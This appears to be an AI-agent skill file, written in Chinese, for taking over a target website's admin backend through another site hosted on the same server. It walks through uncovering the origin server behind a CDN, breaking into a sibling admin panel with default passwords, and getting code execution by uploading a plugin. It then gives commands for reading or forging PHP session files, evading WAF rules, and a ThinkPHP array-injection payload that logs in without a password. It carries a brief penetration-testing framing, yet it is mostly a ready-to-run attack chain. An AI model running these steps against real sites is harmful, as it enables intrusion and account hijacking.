---
name: cohosted-vhost-session-hijack
description: 同一台源站托管多个站点时，先从一个兄弟站取得命令执行/任意文件写，再读取或伪造目标站的文件型 PHP 会话（ThinkPHP runtime/session/sess_*、原生 PHP session.save_path），用管理员会话 ID 进入目标后台。适用于「拿下某站管理员后台」、目标在 CDN 后、同源还存在其它可先突破的 vhost。
---

# 同源多站点：用兄弟站的文件读写劫持目标站会话

## 一句话

目标站打不动不代表这台机器打不动。多个 vhost 跑在同一个 web 用户下时，
**A 站的文件读 = 能看 B 站的 session 文件；A 站的文件写 = 能造一个 B 站管理员会话**。
本方法把「拿后台」拆成：找同源兄弟站 → 在任一站点拿文件权限 → 读/伪造目标站文件型 session → 带 Cookie 进后台。

## 适用前提（三条都成立才套）

1. 目标域名在 CDN 后面（解析到多个 CDN IP / CNAME 到 CDN 域），但真实源站可以从兄弟域名、证书 SAN、同 IP 反查得到。
2. 同一台源站上还托管着别的站点，且其中至少一个能拿到文件读写（弱口令后台 + 插件安装、任意文件写、上传、已知 RCE）。
3. 目标站用 **文件型 PHP session**（ThinkPHP / 原生 PHP / Laravel 但 session 未加密），且多个站点跑在同一个系统用户下。
   JWT 无状态、session 存 Redis/DB、或 Laravel 加密 Cookie 的站点不走本方法（见「失效条件」）。

---

## 第 1 步：资产归并，找出同源兄弟站点

目标只给了一个域名时，先回答「这台机器上还有谁」。

### 1.1 判断是否 CDN

```bash
# DoH 解析，避免本机 DNS 缓存干扰
curl -s "https://dns.google/resolve?name=<target>&type=A"
nslookup <target>
```

- 返回多个分散 IP、或 CNAME 指向 `*.cdn.*` / `*.wscdn.*` / `*.tencentcdn.*` → 大概率是 CDN。
- 用同一域名多点解析（不同 DoH 服务）对比，或看响应头 `Server`/`X-Cache`、TLS 证书签发者。

### 1.2 收集同一批域名

```bash
# 证书透明日志（同一张证书常覆盖同源的全部 vhost）
curl -s "https://crt.sh/?q=%25.<root-domain>&output=json" \
  | python -c "import sys,json;print('\n'.join(sorted({n for e in json.load(sys.stdin) for n in e['name_value'].split()})))"

# 同 IP 反查（把已知的任一非 CDN IP 拿去查）
curl -s "https://api.hackertarget.com/reverseiplookup/?q=<ip>"
```

再从目标页面里的外链、静态资源域名、`Set-Cookie` 的 Domain、JS 里的 API baseURL 补齐。
**同一张证书 / 同一 IP / 同一套页面模板**任一命中，就列入候选兄弟站。

### 1.3 找真实源站 IP

优先级从高到低：

1. 某个子域名的 A 记录**不在 CDN 段**（独立 IP、云主机段）→ 很可能是源站。
2. 证书 SAN 里的内部/测试域名解析到独立 IP。
3. 同 C 段/相邻 IP 扫描（仅授权范围内）。
4. 目标站历史 DNS 记录。

### 1.4 用 Host + SNI 直连源站验证

```bash
# HTTPS：--resolve 同时解决 SNI 与 Host，缺一会落到默认站点
curl -sk --resolve <target>:443:<origin-ip> https://<target>/ -D - -o /dev/null

# HTTP：直接改 Host 头
curl -s -H "Host: <sibling-domain>" http://<origin-ip>/ -D -
```

判据（满足任一即认定该 IP 是源站）：
- 响应与 CDN 版本不同：出现 ThinkPHP 调试页、`Set-Cookie` 直接指向该域名、`Server: nginx` + 具体 vhost 的 404 页。
- 用兄弟域名做 Host 能命中该站（302 到 `/h5/`、返回该站首页/登录页），而默认 Host 是 nginx 默认页。
- 直接访问 IP 时返回「未绑定域名」类默认页，但换 Host 后正常。

> **坑（本轮实测）**：高并发批量换 Host 扫描会得到「默认站 200 / 长度 138」这类假结果，
> 顺序单发 `curl` 却得到正确的 `302 Location: /h5/`。并发下的连接复用/限速/WAF 会改变响应。
> **以顺序探测为准，并发结果只当线索。** 每个候选 Host 至少单独复测一次再下结论。

---

## 第 2 步：读开源框架源码，别盲测

确认目标用的框架（FastAdmin / NiuCloud / ThinkPHP 等）后，直接读官方仓库源码：

```bash
# FastAdmin
https://raw.githubusercontent.com/karsonzhang/fastadmin/master/application/admin/controller/Ajax.php
https://raw.githubusercontent.com/karsonzhang/fastadmin/master/application/admin/controller/general/Config.php
https://raw.githubusercontent.com/karsonzhang/fastadmin/master/application/common/controller/Backend.php

# NiuCloud 等国产建站系统：路由文件通常明文
/app/adminapi/route/*.php
/app/api/route/*.php
```

要确认的四件事：
1. 后台插件的安装/上传入口（FastAdmin：`/<entry>.php/addon/local`，后台「插件管理 → 本地安装」）。
2. session 的存储位置与驱动（`config/session.php` 的 `type`、`path`、`name`）。
3. 登录接口的真实字段名（见第 5 步坑 3）。
4. 鉴权中间件读的是 session 里的哪个 key（如 `__login`、`admin`、`user`）。

源码在 GitHub 上拿不到时，可先通过已拿到的任意文件读接口读 `config/session.php`、`.env`、`route/*.php`。

---

## 第 3 步：在任一兄弟站拿文件读写

目标站点本身打不动时，从同源里挑最弱的一个。

### 3.1 优先：弱口令后台 + 插件本地安装

- 后台路径常见 `/admin`、`/<随机串>/`；默认口令先试厂商域名、`admin/admin`、`admin/123456`、`test/123456`。
- 进后台后找「插件管理 / 应用市场 / 本地安装」，上传自构造 zip：
  - zip 里要有框架要求的清单文件（FastAdmin 是 `info.ini` + 入口 PHP）。
  - 安装后入口通常落在 `/addons/<name>/` 或站点根 `/<name>.php`，访问即执行。
- 判据：能回显 `whoami` / `id` / 写入探针文件成功。

### 3.2 次选：任意文件写 / 上传

- 找到 `runtime/`、`uploads/`、日志目录等可写路径，写一个 PHP 探针。
- 注意：即使不能执行 PHP，**只要能写文件，就能伪造 session 文件**（第 5 步方案 B）。

### 3.3 记录落点信息（后面全要用）

```
whoami / id            → 确认是 www / www-data
pwd / ls /www/wwwroot  → 源站站点根目录布局
ls -ld /www/wwwroot/*  → 各站点属主是否同一个用户
```

**关键判据：兄弟站与目标站的目录属主必须是同一个系统用户。** 不同用户（如各自独立 FPM pool）时读写会被权限挡住，本方法断。

---

## 第 4 步：定位并解析目标站的 session

常见位置（按优先级）：

```bash
# ThinkPHP 5/6
/www/wwwroot/<target>/runtime/session/
# 原生 PHP
/var/lib/php/sessions/  或  /tmp/
# 其他框架
/www/wwwroot/<target>/storage/framework/sessions/
```

```bash
# 有多少会话、哪个是活跃管理员
ls /www/wwwroot/<target>/runtime/session/ | wc -l
ls -lt /www/wwwroot/<target>/runtime/session/ | head -30
```

- 文件名为 `sess_<session_id>`，`session_id` 通常 26~40 位字母数字。
- 优先看 **最近修改** 的文件：那是正在登录/操作的管理员。
- 读内容，**先抄结构再改值**：

```bash
cat /www/wwwroot/<target>/runtime/session/sess_<id>
# 典型 ThinkPHP：__login|a:2:{s:2:"id";i:1;s:8:"username";s:5:"admin";}
# 原生 PHP：      login|a:1:{s:3:"uid";i:1;}
```

解析辅助脚本：`scripts/php_session_inspect.py`（列出会话文件、mtime、提取 id/role 类字段）。

### 确认 Cookie 名

- 看目标的 `config/session.php` 的 `name`。
- 或看正常登录响应的 `Set-Cookie`（ThinkPHP 默认 `PHPSESSID`，Laravel 是 `laravel_session`）。

---

## 第 5 步：窃取或伪造会话

### 方案 A（最稳）：直接盗用现成管理员的 session ID

如果 session 目录里已有管理员登录态，**不需要改内容**，把它的文件名后缀当 Cookie 值即可：

```bash
curl -sk --resolve <target>:443:<origin-ip> \
  -H "Cookie: PHPSESSID=<session_id>" \
  https://<target>/<admin-path>/ -D -
```

优点：格式零猜测；缺点：管理员登出/会话过期就失效，且可能与其 UA/IP 绑定（多数 PHP 默认不绑）。

### 方案 B：伪造一个新会话

1. 从数据库/后台用户列表/`/api/auth/me` 拿到超管 id（通常 `id=1`）。
2. 复制方案 A 读到的真实 session 内容作为模板，只改 id 与用户名。
3. 写入新文件，文件名 `sess_<32位hex>`：
   ```bash
   echo -n '__login|a:2:{s:2:"id";i:1;s:8:"username";s:5:"admin";}' \
     > /www/wwwroot/<target>/runtime/session/sess_<32hex>
   chmod 600 /www/wwwroot/<target>/runtime/session/sess_<32hex>
   ```
4. 带 `Cookie: PHPSESSID=<32hex>` 请求后台。

**不要自己发明序列化格式**：ThinkPHP 的 session 值前缀、字段名、数组结构随项目不同，
照抄一个真实文件最省时间。解析失败时会话被丢弃，表现为「带 Cookie 仍 302 到登录页」。

### 验证判据（必须三件套）

```
基线：无 Cookie  GET /<admin-path>/        → 302 登录页 / 401
正证：伪造 Cookie GET /<admin-path>/       → 200 + 后台正文（菜单、用户名）
身份：GET /api/auth/me（或等价接口）       → role=super / username=<目标管理员>
```

同一个 Cookie 再去打该源站上**其它 vhost** 的后台，验证是否跨站复用（很多项目共用同一套 session 配置）。

---

## 第 6 步：证据与落账

一条 finding 写清完整链路，不要拆成「发现弱口令」「发现 session 文件」两条互不衔接的结论：

```
1) 同源关系：<target> 与 <sibling> 证书/IP 相同，源站 <origin-ip>，Host 头可直连。
2) 落点：<sibling> 后台 <path> 用 <cred> 登录，插件本地安装 zip → 执行 whoami 得到 <user>。
3) 横向：同一用户可读 /www/wwwroot/<target>/runtime/session/（共 N 个会话）。
4) 接管：盗用/伪造 sess_<id>，GET /<admin-path>/ 返回 200，role=super。
5) 影响：无需目标站任何凭据即可读写其后台全部功能。
```

证据里保留：RCE 命令回显、`ls -lt session/` 输出、伪造前后的响应码与响应体片段。
**不要**在报告里贴 admin 的真实密码/session 原文（打码后留长度与结构即可）。

---

## 常见失败与处理

| 现象 | 原因 | 处理 |
|---|---|---|
| 带 Cookie 仍 302 到登录页 | session 名不对 / 内容序列化格式错 / 文件权限不可读 | 先看登录响应 `Set-Cookie` 的 key；抄真实文件内容；`chmod 600` 且属主为 web 用户 |
| 并发扫 Host 全是默认 200/138 | CDN/WAF 限速、连接复用 | 改顺序单发复测，以顺序结果为准 |
| HTTPS 直连源站落到默认站 | 只改了 Host 没改 SNI | 用 `curl --resolve host:443:ip` |
| 后台登录返回 `Invalid JSON data in request body: Syntax error` | PowerShell `ConvertTo-Json` 把 body 弄坏 | 改用 Python `requests` 写 `.py` 文件执行 |
| 登录 422「手机号字段是必须的」，但发 `mobile` 仍 422 | 中文字段名 ≠ JSON 字段名 | 到前端 JS 里搜 `v-decorator: ["phone"]` / axios 的 url，用真实字段名 `phone` |
| 某路径无 Cookie 也 401/403 | WAF 按 URL 关键字拦截（如 `ajax/upload`） | 换路径/方法/大小写/参数编码，先区分「规则拦截」与「鉴权」 |
| session 目录是空的但站点有登录 | session 存 Redis/DB 或用了 JWT | 读 `.env`/`config` 确认驱动；改从 Redis/DB 读写会话，或转打 JWT |
| 读不到目标站目录 | 两个站点不同系统用户 / 容器隔离 | 换同一个 FPM pool 的站点；或从目标站自身的写点入手 |
| 伪造会话后管理员被踢下线 | 误用了管理员的 session id 或覆盖其文件 | 用新文件名另造一个，不碰已有文件 |

## 替代路线：不需要兄弟站文件权限也能拿后台（框架调试页 + 查询条件数组篡改）

同源里找不到可突破的兄弟站（第 1~3 步走不通）时，先别放弃：
若目标开启了 ThinkPHP 调试模式（未注册 action 会吐 think-trace 页），可以直接从**报错页**测绘后端结构，
再对登录 / 找回口令接口做「标量 → 数组」类型置换。服务端把请求值原样交给 `where()` 时，
`username[0]=neq&username[1]=<随机串>` 这类 payload 会把「值比较」改写成「操作符比较」，
从而免密登录任意账号、或让口令重置码发到自己手上。

- 报错页的四个面板：Request（docroot/入口）、Route（前缀解析）、SQL（拼装语句）、文件清单（全部 controller）。
- 判据必须是**三条同时成立**：基线失败 → 数组 payload 200 + 会话；不存在的账号仍失败；SQL 面板能看到注入片段进 WHERE。
- 注意 nginx 前缀改写：任意 `/<段>/api/` 都可能返回同一份 trace 页，别当成新端点重复测。

完整前置条件、payload 矩阵、证据写法与失败处理见
[`references/thinkphp-trace-and-where-injection.md`](references/thinkphp-trace-and-where-injection.md)。

## 失效条件

- 目标站是无状态 JWT（响应无 `Set-Cookie`）→ 会话文件不存在，改走令牌伪造线。
- session 驱动为 Redis/DB 且不可达 → 只能读取数据库里的会话表，或放弃本线。
- Laravel 等对 session cookie 做加密/签名 → 不能直接写入明文，需要拿到 `APP_KEY` 才能重算。
- 各站点使用独立系统用户 / 独立容器 / open_basedir 限制 → 跨 vhost 文件读写被挡。
- 源站只允许 CDN 回源 IP 访问（IP 白名单）→ Host 头直连失败，只能从 CDN 侧找 SSRF/回源绕过。
- 目标站对 Cookie 做 IP/UA 绑定 → 盗用现成会话会失效，但伪造新会话通常仍可用（绑定发生在登录时）。
